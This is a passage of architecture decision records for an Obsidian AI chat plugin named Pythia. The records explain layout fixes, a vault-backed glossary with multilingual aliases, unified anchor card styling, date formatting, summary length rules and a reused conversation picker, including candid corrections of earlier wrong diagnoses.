The lesson is about the assertion, not the CSS: **"does it scroll" was the wrong question; "how tall did the row become" was the one that would have caught this.** The new check records row height and line count, which cannot be satisfied by a 31px overflow.

**2. The dead space was never uncovered leaf. The evidence was bad.**

ADR-132 concluded that `adjustForKeyboard` was shrinking the content pane and leaving a strip of exposed background below it. The load-bearing evidence was a luminance sample showing the strip at 30.0 against a panel background of 34.0 — darker, therefore not the panel. That reading came from a JPEG screenshot, averaged across a band that included the sidebar rail, and compared against a baseline taken elsewhere in the same lossy image.

Re-measured on a PNG, sampling actual RGB across the panel only, the strip is **(26,26,26) — pixel-identical to the chat area above it**. The panel was filling its leaf the whole time. The space is padding inside the input area, and it measures **25 CSS px**: `env(safe-area-inset-bottom)` reserving room for a home indicator, in a stacked sidebar where another leaf sits below and there is no home indicator to clear.

That was the first diagnosis offered in the session. It was abandoned because the JPEG reading appeared to contradict it. **A measurement that overturns a sound mechanical argument deserves more scrutiny than one that confirms it**, and this one got less.

**Decision:** the inset becomes conditional on measurement, because CSS cannot express it. `env(safe-area-inset-bottom)` reports the device inset wherever the element sits, so only the layout can answer "am I the bottom-most thing on screen". `needsBottomSafeArea(containerBottom, layoutHeight)` answers it with a 4px tolerance for sub-pixel layout, and the view sets `--p-bottom-inset: 0px` when the answer is no. The CSS keeps `max(var(--s2), …)` and keeps `env()` as the default, so a full-height Pythia leaf behaves exactly as before and hard rule 7's intent is preserved; the rule's literal text is updated to name the override.

**What ADR-132 keeps:** its change stands on its own merits. Setting an explicit `height` on a pane that is `overflow: hidden` can crop the input area and its mandated padding, and running that arithmetic with no test for whether a keyboard is open was wrong regardless. What is withdrawn is only the claim that this caused the reported strip. Both behaviours now live in `updateViewportInsets`, which applies them together since both are driven by the same events.

**Alternatives rejected:** *Removing the safe-area padding outright* — breaks the full-height case the rule exists for. *A media query or platform check* — neither can see where the element sits in the layout. *Leaving the table to wrap and shrinking its font* — hides the problem and breaks the type scale.

**Consequence:** a wide table now visibly scrolls instead of growing a 400px row, and the composer sits flush with the bottom of its leaf when another leaf is below it. +4 tests (694). Not runtime-verified in Obsidian; the table result is measured in headless Chromium against the real stylesheet, and the inset rule is a pure function tested at the exact geometry of the report.

---

### ADR-135 — Reviewing ADR-134 instead of asserting it

**Status:** Active

**Context:** Two consecutive fixes had shipped without changing what was reported, so the user declined to take a third on trust and asked for a review. That is the correct response to the track record, and "I checked, it's fine" would have been worth nothing. The review looked for ways ADR-134 could fail in the real app rather than in the harness.

**Finding 1 — a real gap in when the inset is recomputed. Fixed.**

`--p-bottom-inset` is only correct if it is recalculated whenever the panel's bottom edge moves. It was wired to `visualViewport` resize and scroll, textarea focus and blur, and once on open. None of those fire when a *leaf* opens, closes or is resized — which is exactly the event that changes whether something sits below Pythia in a stacked sidebar. Open Pythia alone (inset correctly kept), then open a second leaf beneath it, and the dead space returns with nothing to trigger a recompute.

The view now also subscribes to the workspace's `resize` and `layout-change`. The `visualViewport` wiring moved into `watchViewport` in `ui/keyboardInset.ts`, which returns a disposer — those listeners take a `VisualViewport` target that Obsidian's `registerDomEvent` does not accept, so they must be removed by hand, and keeping that next to the rest of the viewport logic makes the obligation visible. Its doc comment states plainly that it covers viewport changes only and that workspace events are the caller's job, so the gap cannot be reintroduced by someone reading only that function.

**Finding 2 — the inset logic verified against the real stylesheet, not a stand-in.**

Headless Chromium reports zero safe-area insets, which would have made a naive test pass for the wrong reason. Substituting the value iOS computes, into the real `styles.css`:

| state | computed `padding-bottom` | gap below the send button |
|---|---|---|
| iOS inset, no override (2.10.1) | 24px | 26px |
| `--p-bottom-inset: 0px` (2.10.2) | 8px | 10px |
| override removed (full-height leaf) | 24px | 26px |

The 26px "before" independently reproduces the 25px measured in the user's screenshot. Two methods, one answer, which is what the earlier JPEG luminance reading failed to provide.

**Finding 3 — the table fix rests on evidence from the user's own screenshot.**

The doubt worth taking seriously was whether the CSS reaches the table at all in the real app: whether `decorateTables` wraps it, and whether the plugin's selector beats Obsidian and the theme, which load after the plugin and win ties (ADR-065).

Both are already proven. `word-break: normal` appears exactly once in the whole stylesheet, inside `.pythia-view .p-scroll-frame > table th, td`. The 2.10.1 screenshot shows `absichtlich`, `Zeilenumbruch` and `sicherzustellen` unbroken where ~~the theme's `break-all`~~ **— corrected in ADR-144: where Pythia's own inherited `word-break: break-word` —** would have split them. That rule can only have applied if the wrapper was present and the selector won. `width: max-content` and `max-width: 32ch` were added to those same selectors, so they reach the table for the same reason. This is stronger than any harness result, because it comes from the user's device.

**The conclusion survives the correction; the reasoning does not.** The evidence proved the selector reaches the table, and it still does. What it did not prove — and was read as proving — is *whose* rule it was beating. The selector had to out-specify an inherited declaration from `.p-ai-body`, not a theme, so it never depended on winning the ADR-065 specificity contest it was credited with winning.

**Stated honestly:** the fix leaves about 8px below the composer, not zero. That is `--s2`, the same rhythm used everywhere else, and the comparison plugin shows none only because its content is an edge-to-edge scrolling list. Anyone expecting a flush edge will still see 8px and should know that is intended.

**Residual risk, not eliminated:** none of this runs inside Obsidian. Layout is measured in Chromium against the real stylesheet, the decision rules are pure functions under test, and the selector question is settled by the user's screenshot — but the combination has not been seen working on the device.

**Consequence:** one genuine defect found and fixed before it could produce a fourth failed attempt, and the two claims that mattered now rest on measurement or on evidence from the reporter's own screen rather than on reasoning alone.

---

### ADR-136 — A glossary: look a term up once, understand it everywhere

**Status:** Active

**Context:** When an answer uses a term the reader does not know, the only ways to ask were a follow-up prompt, which derails the thread, or a fork, which creates a whole conversation to hold one sentence. Both are heavy for "what does this word mean here", and neither leaves anything behind: ask again next week and you pay again.

The user framed the want as "a provider for terms, similar to Tavily". The provider abstraction is right and fits the codebase, where `LLMRouter` over `LLMProvider` is already that shape. The Tavily part is not: an external lookup answers a different question than the one being asked.

**Decision:** three choices, each put to the user with its alternatives, each confirmed.

**1. The definition lives in a vault note, not on the conversation.** A term explained once should be known in conversations that do not exist yet, should be correctable when the model gets it wrong, and should outlive the conversation that happened to ask. None of that is possible in conversation state. The note is plain markdown, `## Term` followed by the definition, so it reads correctly with no plugin installed, supports multi-paragraph entries, and is block-linkable as `[[Glossary#Term]]`. Provenance rides in an Obsidian comment, invisible when read normally. Parsing is deliberately tolerant: a heading with no body yields an empty entry rather than being dropped, because losing a hand-written entry to a strict parser is far worse than carrying an odd one through.

**2. The vault first, then the model given the passage. No web tier.** The vault tier is what makes the feature compound rather than repeat work. The model tier only runs for terms never seen, and receives the passage, which is the entire advantage over a dictionary: a dictionary can say what "Bauteil" means in general, but only the surrounding sentences say which sense an answer meant, and that sense is what the reader is stuck on. A web tier was offered and declined; it would need a key, send the passage off-device, and answer worse than a model holding the passage.

**3. Every occurrence, in every conversation.** The alternative, marking only the passage you looked up, behaves like a favorite and makes you look the same term up repeatedly. Marking globally turns the glossary into a live reading layer.

That third choice is also what made the implementation smaller rather than larger. Because the note is the only source of truth, **no new field was added to `Conversation` at all** — unlike favorites, fork origins and merge links, which each store a span. Terms are matched, not stored.

**Consequences for the painter.** Matching any of N terms anywhere is a different problem from re-finding one stored span. `buildTermMatcher` compiles one alternation over every term rather than running a pass per term, which is the difference between linear and quadratic as the glossary grows, and sorts longest-first because JavaScript alternation is first-match, not longest-match, so "Coding" would otherwise win over "Sparse Coding". Boundaries use lookarounds over `\p{L}\p{N}_` rather than `\b`, which is ASCII-only and would mis-bound German, Greek or Cyrillic terms. The walk skips code, links, citation chips, and text already inside another mark, so a term inside an identifier is not marked and no overlapping wrappers are produced.

**Consequences for the design.** A term mark is the only one of the four that repeats, often many times per screen, which makes its quietness load-bearing rather than a preference: a loud treatment forty times down a page would wreck the prose it exists to help you read. So a dotted underline in `--text-faint`, the conventional affordance for a definition, accent only on hover, and clearly subordinate to the three marks the reader placed deliberately. The definition anchor attaches after the mark's block rather than inline, because a term sits mid-sentence and splicing a block into a sentence reflows the text around it; fork and merge anchors can attach directly because their marks are deliberate, often sentence-length selections.

**Alternatives rejected:** *An external term API first* — the user's own framing, but generic by construction: it cannot disambiguate the sense, which is the actual problem. *Conversation-scoped definitions* — simpler and side-effect-free, but the knowledge never accumulates. *Injecting definitions into the system prompt* — a glossary is a reading aid, like a merge link (ADR-130), and would tax every later turn for a lookup done once. *Marking only the looked-up passage* — makes the feature a note to self rather than a reading layer.

**Consequence:** terminology is answered in place, with no new prompt and no fork, and the answer accumulates in the vault where it can be corrected and reused. Costs: a vault write per new term, which is a visible side effect and is why the note path is a setting; and a glossary that grows without curation will mark more and more text, which the quiet styling is the first defence against. +33 tests (723), covering the parser's tolerance, upsert preserving hand edits and the preamble, longest-match and non-ASCII bounding, and the painter's idempotency and skip rules. Not runtime-verified in Obsidian (no live window here); build, lint, file-size and tests green.

---

### ADR-137 — Glossary terms match their inflections and translations, from a stored list

**Status:** Active

**Context:** ADR-136 matched the stored term and nothing else, case-insensitively and whole-word. The user asked whether synonyms and language variants should be covered. They should: exact matching is a real gap, not a nicety, and it is worst in exactly the conversations this plugin is used for.

Define "Zähler" and the glossary still misses "Zählers" and "Zählern" — in German the uninflected nominative is often the *least* common form in running text. Define "Neuron" and "Neuronen" is unmarked. And because these conversations mix German prose with English technical vocabulary, a term defined in one language is never recognised in the other, which defeats the point of a compounding reading layer: the second occurrence is the one that was supposed to be free.

**Decision:** store the other surface forms on the entry as `aliases`, and get them from the same call that writes the definition.

**1. Stored, not derived.** The obvious alternative is a stemmer or a fuzzy match. Rejected on three counts. It is language-specific, so it would need one implementation per language the user writes in; it is brutal on German compounds, where a stem shared with an unrelated word is common; and above all it cannot be corrected. ADR-136's central choice is that the glossary is a plain note the user can fix by hand when the model is wrong. A stored list keeps that property — a wrong variant is one word to delete in the note — while a stemmer's mistakes are unreachable.

**2. Returned by the definition call, not a second one.** The model that just read the passage is the best available judge of whether the answer's English "counter" means the same thing as its German "Zähler", because it has the passage in hand; a second call would have to be given the same passage again to be as good. It would also double the latency of a lookup the reader is waiting on. So `defineTerm` now asks for a structured reply, `DEFINITION:` and `VARIANTS:`, parsed by `parseDefinitionAndVariants` in the same shape as the existing `TITLE:` / `SUMMARY:` contract. The parser falls back to treating the whole reply as the definition, so a model that ignores the format still produces a usable entry and only loses the variants.

Variants are separated by `|` rather than commas because a surface form may contain spaces ("sparse coding"); commas are accepted only when no `|` appears, so a correctly formatted reply is never re-split. The list is capped at eight, decoration and `(plural)`-style annotations are stripped, and duplicates and the term itself are dropped — one bad reply must not start marking a dozen phrases in every conversation.

**3. The matcher now returns an index, not just a regex.** This is the part that forced a contract change rather than an addition. Before, the matched text *was* the term, so the painter tagged each mark with `match[0]` and the anchor looked that string up directly. With aliases the matched form is usually not the term, so `buildTermMatcher(terms)` is replaced by `buildTermIndex(entries)`, returning `{ matcher, canonical }` where `canonical` maps each normalised surface form back to the term that owns it. `repaintTerms` writes the canonical term into `data-term`, so tapping "Zählern" opens the entry filed under "Zähler" while the text on screen stays as the author wrote it.

Canonical terms are registered before any alias, so one entry's alias can never shadow another entry's own term — otherwise the order of headings in the note would silently decide which definition a word opens. Sorting stays longest-first across terms *and* aliases together, so an alias like "Sparse Coding" still beats a shorter term like "Coding". `GlossaryService.find` and `remove` match aliases too: selecting "Zählern" and pressing Define must find the existing entry rather than paying the model again for a word already known.

**4. Storage rides in the existing marker.** `aliases=a|b|c` joins `source` and `updatedAt` inside the `%% pythia: … %%` comment, placed **last** because it is the only field whose value may contain spaces and therefore needs the run to the closing `%%` as its terminator. `|` and `%` are stripped from a value on write, so a hand-edited alias cannot corrupt the marker. An entry with no variants renders no `aliases=` field at all, leaving notes written before this change byte-identical.

**Alternatives rejected:** *Algorithmic stemming* — per-language, lossy on compounds, and uncorrectable, which conflicts with the vault-first decision. *A separate "find variants" call* — same quality at best, double the wait. *Matching substrings instead of whole words* — would mark "Zähler" inside "Zählerstand", a different concept, and inside unrelated compounds; the whole-word bounding from ADR-136 is what keeps the marking trustworthy. *A `synonyms` heading in the note body* — human-readable, but it would have to be parsed out of prose the user also writes in, and the machine-owned comment already exists for exactly this.

**Consequence:** a term looked up once is recognised in the forms it actually appears in, including across the two languages a conversation mixes, and every one of those forms opens the same entry. Costs: the definition call is now structured, so a model that mangles the format loses its variants (the definition still survives); and the glossary marks more text than before, which makes ADR-136's deliberately quiet styling matter more, not less. The user can delete a wrong variant from the note by hand. +15 tests (738), covering marker round-trip with spaces, separator stripping, alias→canonical resolution, an alias never shadowing another entry's term, longest-match across terms and aliases, and the parser's separator, decoration, cap and fallback rules. Build, lint, file-size and tests green. Not runtime-verified in Obsidian.

---

### ADR-138 — The inline anchors are one component; the fork anchor is its spec

**Status:** Active

**Context:** Three features now open an inline card under a marked passage — fork (ADR-066), merge (ADR-130) and glossary (ADR-136) — and on screen they had stopped looking like the same thing. The glossary anchor rendered with a `--text-faint` left rule and icon, a faint micro-label, a 12px title and a long "Im Glossar öffnen" that pushed the meta row onto a second line; the merge anchor had drifted on the label and title too. Side by side, the glossary card read as disabled rather than as a peer.

The drift came from applying ADR-136's reasoning to the wrong element. That ADR argues, correctly, that a term **mark** must be the quietest of the four, because it is the only one that repeats — a loud treatment forty times down a page wrecks the prose it exists to help you read. That argument was then carried into the anchor, where it does not hold: an anchor never repeats. It is opened one at a time, by a deliberate tap, and it is the answer the user just asked for.

**Decision:** treat the three anchors as one component with one spec, and make the fork anchor that spec, since it is the oldest and the other two were already written as mirrors of it: 2px accent left rule, accent icon, `--text-muted` 600 monospace micro-label, 11.5px `--text-normal` title, 11px `--text-muted` body, and the shared `Öffnen →` open control. Box model, gap, padding, meta row and body typography were already identical across all three and are untouched.

**The one thing that varies is the left rule's stroke: solid fork, dashed merge, dotted term.** One property, three values, carrying the whole distinction — which is what makes it readable at a glance. Colour is not available for that job because all three are accent, and colour was never a good carrier here anyway: it would have to compete with the mark colours the same features already own.

The glossary's open button takes the shared `forkOpenShort` label; the specific wording survives as its tooltip and `aria-label`, so nothing is lost for a screen reader and the meta row stops wrapping. `.p-term-anchor-aliases` drops a `margin-top: -2px` that was fighting the anchor's own 5px gap.

**Alternatives rejected:** *Leave the glossary quiet* — consistent with ADR-136's sentence but not with its reason; the argument is about repetition, and an anchor does not repeat. *Make the glossary rule accent and solid* — then fork and term are distinguishable only by their label text. *A fill or border to separate the three* — ADR-066 chose frameless deliberately; three tinted cards in a transcript is exactly the card soup the design rules forbid.

**Consequence:** the feature the user tapped no longer looks disabled, and a reader who has learned one anchor has learned all three. The rule to keep: **quietness belongs to marks, which repeat, not to anchors, which do not.** No behaviour change, no new tests — CSS and one button label. Build, lint, file-size and 738 tests green.

---

### ADR-139 — One date format, and icons centred on cap height

**Status:** Active

**Context:** Four small things, reported from a screenshot, that are one thing underneath: the meta line under an inline anchor is a row of tiny mono text and 11px icons, and it only reads as a row if every part of it sits on the same line and says only what it has to.

**1. `erklärt von` is gone.** The glossary meta line read "erklärt von Sonnet 5 · …", where fork and merge read "2 Nachrichten · Opus 5 · …". The prefix is the one part of the row the reader already knows — the row is provenance at a glance, and a label explaining that a model name is a model name costs width in a line that has none to spare. The manual case keeps a short marker ("von Hand"), because there the fact *is* the information. `glossarySourceModel` is deleted rather than emptied.

**2. One date format, `15 Sep 2026`, everywhere.** `formatSummaryTimestamp` and `formatTurnDate` both called `toLocaleDateString(undefined, { day, month: "short", year })`, which renders "15. Sept. 2026" in German and "Sep 15, 2026" in US English: different order, different punctuation, different width. In a 9px mono label that is drawn in a fixed rhythm above every turn, a format that changes width under the user is a layout that changes with it — and it cannot be asserted in a test without pinning a locale. So `formatDate` is locale-independent, exactly like `formatClockTime` already was and for the same stated reason. Day-month-year with a three-letter month is also the form that cannot be misread in either language this plugin is used in, unlike anything month-first. `formatSummaryTimestamp` now composes `formatDate` and `formatClockTime` instead of two locale calls, so the clock is 24-hour everywhere too; the history view's month headers use the same month table (`SEP 2026`). Note this makes the month abbreviations English in a German UI — accepted deliberately: these are mono metadata labels, alongside model badges and token counts, not prose.

**3. `Im Glossar öffnen` → `Öffnen →`.** The shared control from ADR-138; the specific wording survives as the tooltip and `aria-label`, so nothing is lost for a screen reader and the meta row stops wrapping onto a second line.

**4. Icons centre on cap height, not on `vertical-align: middle`.** The refresh icon sat visibly low. `middle` centres an inline box on baseline + half the **x-height**, but the text beside it in this row is caps and digits, whose visual centre is baseline + half the **cap height**. Measured in headless Chromium against the real stylesheet: the icon's centre sat 1.09px below the text's cap centre — small, and unmissable once seen at 11px. The fix is a nudge of (cap − x-height) / 2 ≈ 0.09em.

That constant was chosen by measurement, not arithmetic: two candidates were tested across a sans, a serif and a mono face, because a theme can change the font under this rule. The nudge holds within 0.11px in all three. The alternative — giving the button a cap-height box and baseline-aligning it — missed by 1.5–2px in every font, because an inline-flex whose only child is an `<svg>` has no baseline and falls back to its bottom margin edge. Applied to all three anchors, per ADR-138.

**Consequence:** the meta row reads as one line again. The rule worth keeping: **`vertical-align: middle` is centred on x-height, so it is wrong next to caps, digits or small-caps labels — which is most micro-labels.** +5 tests (743), all on the date formatters, which are only testable at all because they no longer depend on the runtime locale. Build, lint, file-size and tests green. Not runtime-verified in Obsidian.

---

### ADR-140 — The template is a reference, not a caption

**Status:** Active — supersedes ADR-129's placement of the template caption

**Context:** ADR-129 moved the template name out of the header and into the assistant turn label, `OPUS 5 · PODCAST SUMMARY · 02:44 · ↑3.300 ↓5.139`. That was right to remove it from the header and wrong about where it landed. The turn label is a row of *facts about the generation* — which model, when, how many tokens — all of them numbers or identifiers that belong to that one turn. A template is not that. It is a note in the vault, written by the user, that the answer was produced through.

Meanwhile the answer already has a place for "what this was made from": the sources row that web search introduced, which lists numbered web pages and `[[wikilinks]]` to vault notes. The template belonged there the whole time, and the user asked for it directly.

**Decision:** the template moves from the turn label to the sources row, as its own labelled line above the citations.

**1. First, always.** It is the frame the answer was written in, not one of the passages inside it — everything listed below it was read *through* it. Ordering it after the web sources would file it as one citation among seventeen.

**1a. The rows run from the user outwards: TEMPLATE → VAULT → WEB.** The template is theirs and framed the whole answer; the vault notes are their own knowledge, which they can open and correct; the web is the outside, and the only part that can rot, move, or mislead. Top-down therefore moves from what the reader owns to what they do not, which is also roughly the order in which they should trust it — and it puts the longest, most-wrapping row (seventeen web chips, in the reported case) at the bottom where its wrapping disturbs nothing above it.

This also removed a conditional: the vault row used to be relabelled `SOURCES` when no web row was present, so the same row read two different ways depending on what else happened to be on screen. It is now always `VAULT`. One label per row type.

**2. A wikilink, `[[Podcast Summary]]`.** Not a new affordance: vault citations in this same row are already rendered as `[[…]]`, and the two now share one `renderWikilink`. In Obsidian, `[[…]]` is what "a note you can open" looks like, which is exactly what the user asked for — the template is now openable, which as a label it never was.

**3. No number.** This is the one structural difference from a citation, and it carries meaning. The numbers in this row are citation indices that match the superscript chips in the prose; nothing in the answer cites its template, so a number would be an affordance pointing at nothing.

**Harmony between WEB and TEMPLATE** — the question the user actually asked — comes from making them the same component and letting only the meaningful differences show:

| | shared | differs |
|---|---|---|
| label | 9px mono, uppercase, `--text-faint`, **54px column** | the word |
| chip | 11.5px, accent, click-to-open | numbered + `↗` (web, leaves the app) vs `[[…]]` (vault, stays) |

The 54px label column is new and is the part that makes it read as one block: with three stacked rows, ragged labels would start their chips at three different x positions. ~~54px is the reference row's existing label width, so Pythia now has one label-column width rather than two~~ — **corrected in ADR-144: the reference row has no label.** `docs/design.md` and `CLAUDE.md` both described a `REFERENZ` label in a 54px column that `.p-ref-row` has never rendered, and this ADR leaned on that description without checking the DOM. The number is still right, for the surviving reason: it clears the widest label (`TEMPLATE`, measured at 49px) with room for a wider theme monospace. `min-width`, not `width`, so a long translation is never clipped.

**Which turns show it: unchanged.** `turnTemplateCaption` still decides — the first answer, and again wherever a second template takes over. That rule was ADR-129's good half, and it moves with the fact rather than being re-derived. A template applies to every answer under it, so listing it on every turn would be *truthful* and would also repeat a constant down the whole transcript, which is the noise ADR-129 removed in the first place.

**And it is removed from the turn label, not duplicated.** Two copies of one string on one turn is the worst of both placements.

**Alternatives rejected:** *Icons instead of the word labels* — considered and declined: see the table below for what the words cost and buy. *Keep the caption and add the row* — duplication. *Show the template on every assistant turn* — repeats a constant; the reader learns it once. *A distinct colour or icon for the template chip* — a third treatment to distinguish something the label already names, in a row whose whole job is to be quiet. *Order it last, after the citations* — files the frame as one of the contents.

**On replacing the labels with icons.** Asked directly, and the answer is no. Three reasons, in order of weight — the third of which, pairing with the reference row's label, is withdrawn by ADR-144: that label does not exist. The first two stand on their own. The labels name *kinds*, and the three kinds have no distinct conventional glyphs: `globe` reads as web, but a template and a vault note are both "a document", and at 11px `file-text` and `vault` are the same small rectangle — the reader would be learning a private mapping to save reading three short words once. The column is passive: it is read on first encounter and skipped forever after, unlike a toolbar icon that is aimed at and pressed, so the usual argument for icons (a target, repeatedly hit, in tight space) does not apply. And the words pair this row with the REFERENZ row above the composer, which uses a text label in the same 54px column — replacing one and not the other would break the harmony this ADR just established. The one real gain would be about 34px of width back for the chips, which at 17 web chips is worth roughly half a chip per line. If that trade is ever wanted, the shape is icon-only in a ~20px column with `aria-label` carrying the word — not icon *plus* text, which is redundant and wider than either.

**Consequence:** the template is now openable with one tap, sits with the other provenance instead of among the token counts, and the turn label is back to being facts about the generation. +14 tests (752), including the first coverage `ui/sourcesRow.ts` has had. Build, lint, file-size and tests green. Not runtime-verified in Obsidian.

---

### ADR-141 — Summaries: a contract the model can count, and a ceiling the display owns

**Status:** Active

**Context:** Reported from a merge anchor in the wild, three complaints about generated summaries: they vary wildly in length by model, some carry the instruction into the output, and some arrive as bullet lists inside a five-line inline card.

The instruction leakage is the interesting one, because the prompt already forbade it — or appeared to. It banned the *opening phrases*: "This conversation…", "The user…", "We discussed…". The reported summary opened "A German-language summary was generated and inserted at the top of the source note `_inbox/Unbenannt.md`" and closed "The summary was placed at the top of the note as requested." Both perfectly legal under a rule that only polices the first five words.

And the model was not misbehaving. That conversation's *content* was a task: read a podcast transcript, write a summary into a note. Asked to summarize the substance of a conversation whose substance was an action, a model reports the action. The old rule also asked for "important outputs", which actively invites it. The fix is to ban the act, not the phrasing, and to say what to do instead: if the conversation produced a document, summarize what the document **says**.

**Decision:** one shared `SUMMARY_RULES` block behind both `generateSummary` and `generateSummaryWithTitle` — which were carrying two drifting copies of the same instructions — plus a display ceiling that does not depend on the model complying.

**1. A length the model can count.** "Keep it brief and factual" is read very differently by different models, which is exactly what was reported. "At most five sentences and under 100 words" can be counted while writing; "brief" cannot. Five and not two because the summary is also read back as a fork's context (`PRIOR_SUMMARY_INSTRUCTION`) — it has to carry the topic, not just label it.

**2. Prose only.** No headings, lists, bold or code. The summary renders in three places, the smallest of which is an inline anchor a few lines tall; list structure is built for a page and inflates that card without adding meaning at this length. The favorites summary is deliberately exempt — it is a study aid whose structure is the point.

**3. The token cap is not the lever, and was left alone.** Cutting `maxTokens` from 1024 to something that forces brevity produces a truncated summary, not a short one — and on a reasoning model the same budget also pays for hidden reasoning, so a low cap can return nothing at all. The cap stays a safety valve; the sentence count is the contract.

**4. The display carries its own ceiling.** A prompt is a request. Beyond model compliance, every summary already stored in a conversation was written under the looser rules and will never be regenerated unless the user asks for it — so a prompt-only fix leaves the reported screens exactly as they are. `clampSummary` bounds the inline fork and merge anchors at five lines with a fade and a "mehr" control, and the control appears **only when the content really overflows**, measured after layout. A summary that fits shows no affordance, because there is nothing behind it.

Clamp-and-expand rather than a fixed-height scroll box: the summary bar at the top of a conversation does use internal scrolling, but it is sticky chrome. An inline block mid-transcript that swallows the page scroll is a worse thing on touch. The summary *card* needed nothing — it is collapsed by default, so its length is already opt-in; the anchor is always open, which is what made it the reported surface.

Measured in Chromium against the real stylesheet: the reported summary renders 7 lines unclamped and exactly 5 clamped.

**Alternatives rejected:** *Strip the meta-narration in post-processing* — a regex for "was generated and inserted", "as requested" and their translations, applied to model prose, in two languages; it would mangle a legitimate sentence eventually and leaves the cause in place. *Summarize the summary when it is too long* — a second model call to repair the first. *Let the anchor grow* — that is the reported bug. *Drop the summary from the anchor and show only the title* — the summary is the reason the anchor exists.

**Consequence:** new summaries are bounded and about the subject rather than the session; existing ones are bounded on screen whatever they say. The rule worth keeping: **a prompt rule that names phrasings will be obeyed literally and evaded structurally — ban the behaviour, and say what to do instead.** +6 tests (758). Build, lint, file-size and tests green. Not runtime-verified in Obsidian, and the prompt half cannot be verified here at all: only real generations across models will show whether the contract holds.

---

### ADR-142 — A link is a fork, stated in the other direction

**Status:** Active — supersedes the dashed treatment of ADR-130's anchor and banner, and narrows ADR-138's stroke rule

**Context:** ADR-130 built merge as the inverse of fork and then dressed it as a different thing: a dashed left rule on the anchor, a dashed rule on the banner, `git-merge` for an icon, and the label `VERKNÜPFT` / `MERGED`. The user's objection is that this contradicts what the feature is — "you yourself wrote it's same same but different to forking" — and they are right. A fork and a link are one relationship seen from two ends: a fork says *this passage continues over there*, a link says *this passage belongs with over there*. Nothing about that difference is worth a different card.

The dashed rule came from ADR-138's rule that the stroke pattern distinguishes the three anchor types. That was the right instinct applied one type too far: the glossary term genuinely is a different kind of thing (a definition, not a conversation), but fork and link are the same kind and should read as the same kind.

**Decision:** the link anchor and the merged-from banner ARE the fork anchor and the fork banner. Not "styled to match" — grouped into the same CSS rules, so there is no second copy to drift. Verified in Chromium against the real stylesheet: every compared computed property of the two anchors, and their rendered height, is identical.

Two deliberate exceptions, both requested:

**1. The unlink control stays in the meta line.** A link can be removed; a fork cannot be un-forked. That control is the one functional difference between the two cards, and it lives where a card's controls live.

**2. The header is the link icon and the word `VERKNÜPFUNG`.** The icon is `link` — the meta line's `unlink` control stated positively — rather than `git-merge`, which is a developer's metaphor for something the user calls a Verknüpfung. The label changes from the past participle `VERKNÜPFT` ("linked", describing a state) to the noun `VERKNÜPFUNG` ("link", naming the thing), because the header names what the card is, the way `ABZWEIGUNG` does. `mergedFromLabel` follows: "Verknüpfung von".

With the cards unified, the header icon and word are the *only* thing telling them apart on screen — which is exactly what a header row is for, and why the label had to stop being a state.

**What did NOT change: the mark in the text.** A merge link is still a dashed accent underline, a fork origin still an accent fill. This looks like an inconsistency and is the opposite: with the two anchors now identical, the mark is the only place the distinction survives *before* the reader taps. Making both an accent fill would mean the reader learns which kind of thing they opened only after opening it, and ADR-130's original objection stands too — two identical accent fills side by side in one paragraph are unreadable. One place to tell them apart is enough; zero is not.

**ADR-138's stroke rule is narrowed, not dropped.** Solid accent now means "a conversation" (fork or link); dotted faint-to-accent still means "a glossary term". The rule was one property carrying a three-way distinction, and it is now carrying the distinction that actually exists.

**Alternatives rejected:** *Keep the dashed rule, change only the label* — the dash was the loudest signal that these were different things. *Unify the marks too* — removes the last pre-tap signal, see above. *Make the merge anchor reuse the `.p-fork-anchor-*` class names outright* — tempting, and it would guarantee identity, but the class name is also how `MergeController` finds its own nodes, and renaming them for tidiness risks the controllers reaching into each other's DOM.

**Consequence:** 34 lines of duplicated CSS deleted, and the two features read as the pair they are. The rule worth keeping: **when two features are the same idea in opposite directions, the default is one component with a different label — a different visual treatment has to earn its place, and "so you can tell them apart" is already answered by the label.** No behaviour change; build, lint, file-size and 758 tests green. Not runtime-verified in Obsidian.

---

### ADR-143 — Choosing a conversation happens in the conversation panel

**Status:** Active

**Context:** Linking a passage opened a `ConversationSuggestModal` — a second, differently-shaped search over the same list of conversations, reachable from the same screen as the one ADR-107 had just made canonical. ADR-107's words were "the single in-view conversation-search surface", and ADR-130 added a second one three days later without noticing.

The user's framing is the correct one: the established search view should open and the selection should happen there. Two searches over one list is not a preference; it is the user having to learn twice, and having to notice which one they are in — the modal has no date grouping, no fork indentation, no related-conversations affordance, and a different keyboard model.

**Decision:** `openHistoryView(pick?)` takes an optional pick descriptor. Without it the panel behaves exactly as before: tap a row, switch to that conversation. With it, tapping a row closes the panel and hands the conversation to the caller instead. Search, ranking, snippets, date grouping and the keyboard model are the same code, because they are the same panel.

`cmdMergeConversation` now calls `view.pickConversation({ excludeId, placeholder, onPick })` and does its linking work in the callback. The modal is gone from that path.

**Three things change while picking, each because the panel's *purpose* changed:**

- **The delete control is hidden.** A trash icon one thumb-width from every row is the wrong thing to offer when the intent is "choose this one". Same for the long-press row menu, which is delete plus relate.
- **The source conversation is excluded.** A passage cannot be linked to the conversation it is in, and offering a row that will be refused is worse than not offering it.
- **The placeholder is the caller's.** "Mit Gespräch verknüpfen…" instead of the generic search prompt, so the panel says what it is being used for. It is the only signal that the same panel is in a different mode, which is why it is not optional.

**The modal stays where it is still right.** `cmdBrowseConversations` and the resume-conversation command are invoked from Obsidian's command palette, which can run with no Pythia view open at all. ADR-107's rule is about the *in-view* surface; a palette command is not in view, and a modal is the right shape there.

**A latent bug surfaced while testing this.** `this.historyCleanup = close` was assigned inside the panel's focus `setTimeout(…, 0)`, so for one tick after opening, the panel was open and the controller did not know it. A second open in that window stacked a second overlay rather than toggling. Unreachable by tapping, reachable by code — the picker can be opened from a selection toolbar while the panel is already up. The assignment moved to the synchronous path; Escape stays bound a tick late, which is what the timeout was actually for.

**Alternatives rejected:** *Keep the modal and restyle it to match* — two implementations of one thing, which this codebase has already watched drift twice (ADR-138, ADR-142). *A dedicated picker component* — a third surface to fix the problem of having two. *Reuse the panel but keep the delete controls* — consistency with browse mode, at the cost of putting a destructive control under a thumb that is aiming to select.

**Consequence:** one conversation search in the app, in one place, with one set of behaviours — and anything that needs the user to name a conversation from now on has a home rather than a reason to write another modal. Paid for structurally rather than in lines: the mount fixture moved to `tests/helpers/viewHarness.ts` and the conversation-panel describes to `tests/historyPanel.test.ts`, which drops `tests/viewRender.test.ts` from 650 lines to 331 and **removes the last grandfathered test-file ceiling** from the ADR-097 ratchet. +8 tests (766). Build, lint, file-size and tests green. Not runtime-verified in Obsidian.

---

### ADR-144 — Corrections: Pythia broke its own words, and a label that never existed

**Status:** Active — corrects ADR-131, ADR-135 and ADR-140

